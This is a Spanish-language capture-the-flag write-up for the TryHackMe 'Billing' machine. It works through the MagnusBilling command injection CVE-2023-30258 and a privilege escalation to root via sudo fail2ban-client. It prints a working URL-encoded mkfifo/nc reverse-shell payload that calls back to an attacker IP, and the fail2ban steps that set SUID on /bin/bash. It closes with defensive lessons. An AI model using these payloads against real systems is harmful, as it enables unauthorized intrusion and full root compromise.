# Writeup: Billing (TryHackMe — Media)

Billing es una máquina **Media** de TryHackMe que expone un servidor Linux con **MagnusBilling**, una plataforma de facturación y gestión VoIP. El compromiso inicial se produce a través de **CVE-2023-30258**, una inyección de comandos no autenticada en el script de demostración `icepay.php` que permite ejecutar comandos como el usuario `asterisk`. La enumeración post-explotación revela que `asterisk` puede ejecutar `sudo fail2ban-client` sin contraseña. Aprovechando la capacidad de `fail2ban-client` para definir acciones arbitrarias que se ejecutan como root, se consigue escalar privilegios mediante la creación de una jail maliciosa que establece el bit SUID en `/bin/bash`.

---

## Fase 1: Reconocimiento

Escaneo de puertos completo:

```bash
sudo nmap -sS --min-rate 500 -p- -Pn -n -vv 10.64.145.78 -oG allPorts
```

**Resultado (extracto):**

```
PORT     STATE SERVICE REASON
22/tcp   open  ssh     syn-ack ttl 62
80/tcp   open  http    syn-ack ttl 62
3306/tcp open  mysql   syn-ack ttl 62
5038/tcp open  unknown syn-ack ttl 62
```

Escaneo de servicios y versiones:

```bash
nmap -sCV -p 22,80,3306,5038 10.64.145.78 -oN targeted
```

**Resultado:**

```
22/tcp   open  ssh      OpenSSH 9.2p1 Debian 2+deb12u6 (protocol 2.0)
80/tcp   open  http     Apache httpd 2.4.62 ((Debian))
|_http-title: Did not follow redirect to ./mbilling
| http-robots.txt: 1 disallowed entry /mbilling/
3306/tcp open  mysql    MariaDB 10.3.23 or earlier (unauthorized)
5038/tcp open  asterisk Asterisk Call Manager 2.10.6
```

**Observaciones clave:**

- **SSH** en el puerto 22 (OpenSSH 9.2p1 sobre Debian 12).
- **HTTP** en el puerto 80 con Apache 2.4.62. La raíz redirige a `./mbilling`, lo que revela el directorio de la aplicación.
- **MySQL/MariaDB** en el 3306, no autorizado (probablemente solo accesible desde localhost).
- **Asterisk Call Manager** en el 5038, el gestor de la centralita VoIP. Esto confirma que el servidor ejecuta Asterisk, el motor de telefonía IP que MagnusBilling gestiona.

---

## Fase 2: Enumeración web — MagnusBilling

El puerto 80 sirve **MagnusBilling**, una plataforma de facturación y gestión VoIP de código abierto que administra llamadas, tarifas, clientes y rutas de comunicación en sistemas de telefonía IP.

La enumeración de directorios con `feroxbuster` no reveló nada especialmente interesante más allá de la estructura típica de la aplicación (`/mbilling/`, `/mbilling/lib/`, `/mbilling/fpdf/`, `/mbilling/resources/`). Sin embargo, **buscar vulnerabilidades conocidas para MagnusBilling en internet** nos condujo directamente a **CVE-2023-30258**, y la enumeración confirmó que el endpoint vulnerable existe en el objetivo:

```
http://10.66.166.20/mbilling/lib/icepay/icepay.php
```

---

## Fase 3: Análisis en profundidad de CVE-2023-30258

### 3.1 Descripción técnica

**CVE-2023-30258** es una **inyección de comandos del sistema operativo (CWE-78)** en MagnusBilling versiones **6.x y 7.x** (anteriores al commit `7af21ed620`). El fallo se localiza en el archivo **`lib/icepay/icepay.php`**, en la **línea 753**, donde el parámetro GET **`democ`** se pasa **directamente** a la función `exec()` de PHP **sin ningún tipo de sanitización**.

La función `exec()` de PHP ejecuta un comando a través del shell del sistema (`/bin/sh -c`), por lo que **cualquier metacaracter del shell** (`;`, `|`, `&`, `` ` ``, `$()`, etc.) presente en el valor de `democ` se interpreta como parte del comando. Esto permite a un atacante **no autenticado** inyectar comandos arbitrarios que se ejecutarán con los privilegios del usuario del servidor web (`www-data` o, en este caso, `asterisk`).

### 3.2 Contexto del código vulnerable

El archivo `icepay.php` es **código de demostración** de la pasarela de pago Icepay, incluido en MagnusBilling para mostrar cómo integrar dicha pasarela. El fragmento vulnerable (simplificado) es similar a:

```php
$democ = $_GET['democ'];
exec($democ);   // Ejecución directa sin sanitizar
```

La variable `$democ` se toma **sin validación** del parámetro GET y se pasa a `exec()`. Un atacante puede enviar una petición como:

```
GET /mbilling/lib/icepay/icepay.php?democ=test; id; HTTP/1.1
```

El shell interpreta:

1. `test` → comando inexistente (falla).
2. `;` → separador de comandos.
3. `id` → comando inyectado.
4. `;` → separador final.

El resultado de `id` **no se refleja en la respuesta HTTP** (la inyección es **blind**), pero el comando **se ejecuta** igualmente.

### 3.3 Impacto

La vulnerabilidad tiene un **CVSS de 9.8 (Crítico)** y un **EPSS del 94.3%**, lo que refleja su alta explotabilidad y probabilidad de ser atacada en el mundo real. Un atacante no autenticado puede:

- Ejecutar comandos arbitrarios en el servidor.
- Comprometer la base de datos de facturación y la centralita VoIP.
- Si el usuario del servidor web (`asterisk`) tiene permisos adicionales (como `sudo`), **escalar a root**.

---

## Fase 4: Explotación de CVE-2023-30258

### 4.1 Verificación de la inyección de comandos

Para confirmar la vulnerabilidad, se inyecta un comando `ping` con el objetivo de recibir tráfico ICMP en la máquina atacante:

```http
GET /mbilling/lib/icepay/icepay.php?democ=test;ping%20-c%204%20192.168.161.134; HTTP/1.1
Host: 10.66.166.20
...
```

**Resultado en `tcpdump`:**

```
18:03:35.325903 IP 10.66.166.20 > 192.168.161.134: ICMP echo request, id 2782, seq 1, length 64
18:03:36.328276 IP 10.66.166.20 > 192.168.161.134: ICMP echo request, id 2782, seq 2, length 64
...
```

**Hallazgo:** se reciben paquetes ICMP en la máquina atacante, lo que confirma que **el comando inyectado se ejecuta en el servidor**.

### 4.2 Reverse shell

Se construye un payload de reverse shell que utiliza `mkfifo` para crear un named pipe y `nc` para conectar de vuelta a la máquina atacante. El payload se URL-encodea para ser enviado en el parámetro `democ`:

```http
GET /mbilling/lib/icepay/icepay.php?democ=test%3brm+/tmp/f%3bmkfifo+/tmp/f%3bcat+/tmp/f|bash+-i+2>%261|nc+192.168.161.134+443+>/tmp/f; HTTP/1.1
Host: 10.66.166.20
...
```

**Listener en la máquina atacante:**

```bash
nc -nlvp 443
```

**Resultado:**

```
connect to [192.168.161.134] from (UNKNOWN) [10.66.166.20] 35034
bash: cannot set terminal process group (1231): Inappropriate ioctl for device
bash: no job control in this shell
asterisk@ip-10-66-166-20:/var/www/html/mbilling/lib/icepay$ whoami
asterisk
```

**Hallazgo:** shell como **`asterisk`**, el usuario del servidor web. El proceso `asterisk` es el usuario con el que se ejecuta el servidor web, algo habitual en instalaciones de MagnusBilling que integran Asterisk y el panel web bajo el mismo usuario.

---

## Fase 5: Foothold y enumeración post-explotación

### 5.1 Usuarios del sistema y flag de usuario

```bash
cat /etc/passwd | grep bin/bash
```

**Resultado:**

```
root:x:0:0:root:/root:/bin/bash
magnus:x:1000:1000:magnus,,,:/home/magnus:/bin/bash
debian:x:1003:1003:Debian:/home/debian:/bin/bash
```

**Hallazgo:** además de `root`, existen los usuarios `magnus` y `debian`. El usuario `magnus` es el propietario de la aplicación MagnusBilling.

```bash
ls /home/magnus/
```

**Resultado (extracto):**

```
user.txt
```

**Hallazgo:** la flag de usuario está en `/home/magnus/user.txt`. Como `asterisk` tiene acceso de lectura, se puede leer sin necesidad de escalar a `magnus`.

### 5.2 Enumeración de privilegios sudo

```bash
sudo -l
```

**Resultado:**

```
Matching Defaults entries for asterisk on ip-10-66-166-20:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

Runas and Command-specific defaults for asterisk:
    Defaults!/usr/bin/fail2ban-client !requiretty

User asterisk may run the following commands on ip-10-66-166-20:
    (ALL) NOPASSWD: /usr/bin/fail2ban-client
```

**Hallazgo crítico:** `asterisk` puede ejecutar **`/usr/bin/fail2ban-client` como root sin contraseña**. La entrada `Defaults!/usr/bin/fail2ban-client !requiretty` indica que se ha configurado explícitamente para permitir su ejecución sin TTY, lo que sugiere que está pensado para ser usado de forma automatizada. Esta es la vía de escalada.

---

## Fase 6: Escalada de privilegios — `fail2ban-client`

### 6.1 ¿Qué es fail2ban y por qué es peligroso con `sudo`?

**Fail2ban** es una herramienta de seguridad escrita en Python que protege servidores contra ataques de fuerza bruta y accesos no autorizados. Monitoriza los logs de los servicios (SSH, Apache, etc.) y, cuando detecta demasiados intentos fallidos desde una IP, **ejecuta una acción** definida en la configuración de la *jail* correspondiente. Las acciones típicas son `iptables`, `nftables` o el envío de un correo de alerta.

`fail2ban-client` es la interfaz de línea de comandos para administrar el demonio de fail2ban. Permite **añadir jails**, **configurar acciones** y **disparar baneos**. El problema es que, cuando se ejecuta con `sudo`, el demonio de fail2ban (que corre como root) **ejecuta la acción configurada con privilegios de root**.

**La vulnerabilidad de diseño:** si un atacante puede controlar la **acción** (`actionban`) de una jail, puede hacer que fail2ban ejecute **cualquier comando como root**. Esto no es un "bug" en el sentido estricto: es el comportamiento **previsto** de fail2ban (la acción de un baneo debe ejecutarse como root para poder modificar las reglas del firewall). El riesgo surge cuando se concede `sudo fail2ban-client` a un usuario no privilegiado, porque ese usuario puede **definir la acción** que se ejecutará como root.

**GTFOBins** documenta esta técnica: `fail2ban-client` permite ejecutar comandos no interactivos como el usuario privilegiado cuando se invoca mediante `sudo`, porque los privilegios adquiridos **no se pierden**.

### 6.2 Secuencia de explotación

El objetivo es conseguir que fail2ban ejecute un comando que otorgue privilegios de root al usuario `asterisk`. La técnica más limpia es **establecer el bit SUID en `/bin/bash`**, lo que permite obtener una shell con `euid=0` ejecutando `/bin/bash -p`.

**Paso 1 — Crear una jail vacía:**

```bash
sudo fail2ban-client add x
```

**Resultado:**

```
Added jail x
```

**Paso 2 — Añadir una acción a la jail:**

```bash
sudo fail2ban-client set x addaction x
```

**Resultado:**

```
x
```

**Paso 3 — Definir el comando que se ejecutará cuando se dispare la acción (`actionban`):**

```bash
sudo fail2ban-client set x action x actionban "/bin/bash -c 'chmod +s /bin/bash'"
```

**Resultado:**

```
/bin/bash -c 'chmod +s /bin/bash'
```

**Análisis:** el parámetro `actionban` define el comando que fail2ban ejecutará cuando se produzca un baneo en la jail `x`. El comando es `chmod +s /bin/bash`, que establece el bit **SUID** (Set User ID) en `/bin/bash`. Cuando un binario tiene el bit SUID y es propiedad de root, **cualquier usuario que lo ejecute obtiene los privilegios del propietario** (root), independientemente de su propio UID.

**Paso 4 — Iniciar la jail:**

```bash
sudo fail2ban-client start x
```

**Resultado:**

```
Jail started
```

**Paso 5 — Disparar la acción mediante un baneo simulado:**

```bash
sudo fail2ban-client set x banip 1.1.1.1
```

**Resultado:**

```
1
```

**Análisis:** al "banear" la IP `1.1.1.1`, fail2ban ejecuta el comando definido en `actionban` **como root**. El comando `chmod +s /bin/bash` se ejecuta y el bit SUID se establece en `/bin/bash`.

**Paso 6 — Verificar el bit SUID:**

```bash
ls -la /bin/bash
```

**Resultado:**

```
-rwsr-sr-x 1 root root 1265648 Apr 18  2025 /bin/bash
```

**Hallazgo:** el archivo `/bin/bash` ahora tiene los permisos `-rwsr-sr-x`. La `s` en la posición del propietario (`rws`) indica que el bit **SUID** está activo.

**Paso 7 — Obtener shell como root:**

```bash
/bin/bash -p
```

**Resultado:**

```
bash-5.2# whoami
root
```

**Análisis:** el flag `-p` (privileged) es **esencial**. Sin él, bash **dropea los privilegios** cuando detecta que el UID real (el de `asterisk`, ~1000) es distinto del UID efectivo (0), por seguridad. Con `-p`, bash **mantiene el euid 0** y proporciona una shell como root. El resultado es una shell con `uid=0(root)`.

---

## 📌 Conclusión

1. **Reconocimiento** → SSH, HTTP (Apache + MagnusBilling), MySQL y Asterisk Call Manager.
2. **Enumeración web** → identificación de MagnusBilling y del endpoint vulnerable `icepay.php`.
3. **CVE-2023-30258** → inyección de comandos no autenticada en el parámetro `democ` → ejecución de comandos como `asterisk`.
4. **Foothold** → reverse shell como `asterisk`; flag de usuario en `/home/magnus/user.txt`.
5. **Enumeración de privilegios** → `sudo -l` revela `NOPASSWD: /usr/bin/fail2ban-client`.
6. **Escalada** → creación de una jail maliciosa, definición de `actionban` como `chmod +s /bin/bash`, disparo del baneo → `/bin/bash -p` → **root**.

---

## 📚 Lecciones aprendidas

1. **CVE-2023-30258: el código de demostración nunca debe llegar a producción**  
   El archivo `icepay.php` es un ejemplo de integración de una pasarela de pago que se incluye en MagnusBilling. Pasar el parámetro `democ` directamente a `exec()` sin sanitizar es una vulnerabilidad crítica (CVSS 9.8). **Eliminar los archivos de demostración** antes de desplegar la aplicación, o al menos restringir su acceso.

2. **`sudo fail2ban-client` equivale a root**  
   `fail2ban-client` permite definir acciones que se ejecutan como root cuando se dispara un baneo. Conceder `sudo` sobre esta herramienta a un usuario no privilegiado es **equivalente a darle root**. Auditar las entradas de `sudoers` y eliminar `fail2ban-client` de las concesiones `NOPASSWD`.

3. **El bit SUID en `/bin/bash` es una escalada trivial**  
   Cualquier binario con SUID y propietario root permite obtener una shell privilegiada. `bash -p` es el método estándar para aprovechar el SUID en bash. Monitorizar cambios en los permisos de binarios críticos (`/bin/bash`, `/bin/sh`, `/usr/bin/passwd`, etc.).

4. **La inyección de comandos es *blind*, pero igual de letal**  
   Aunque el output de `id` no se refleje en la respuesta HTTP, el comando se ejecuta. Las reverse shells y los volcados a archivos en el webroot son técnicas estándar para explotar inyecciones ciegas.
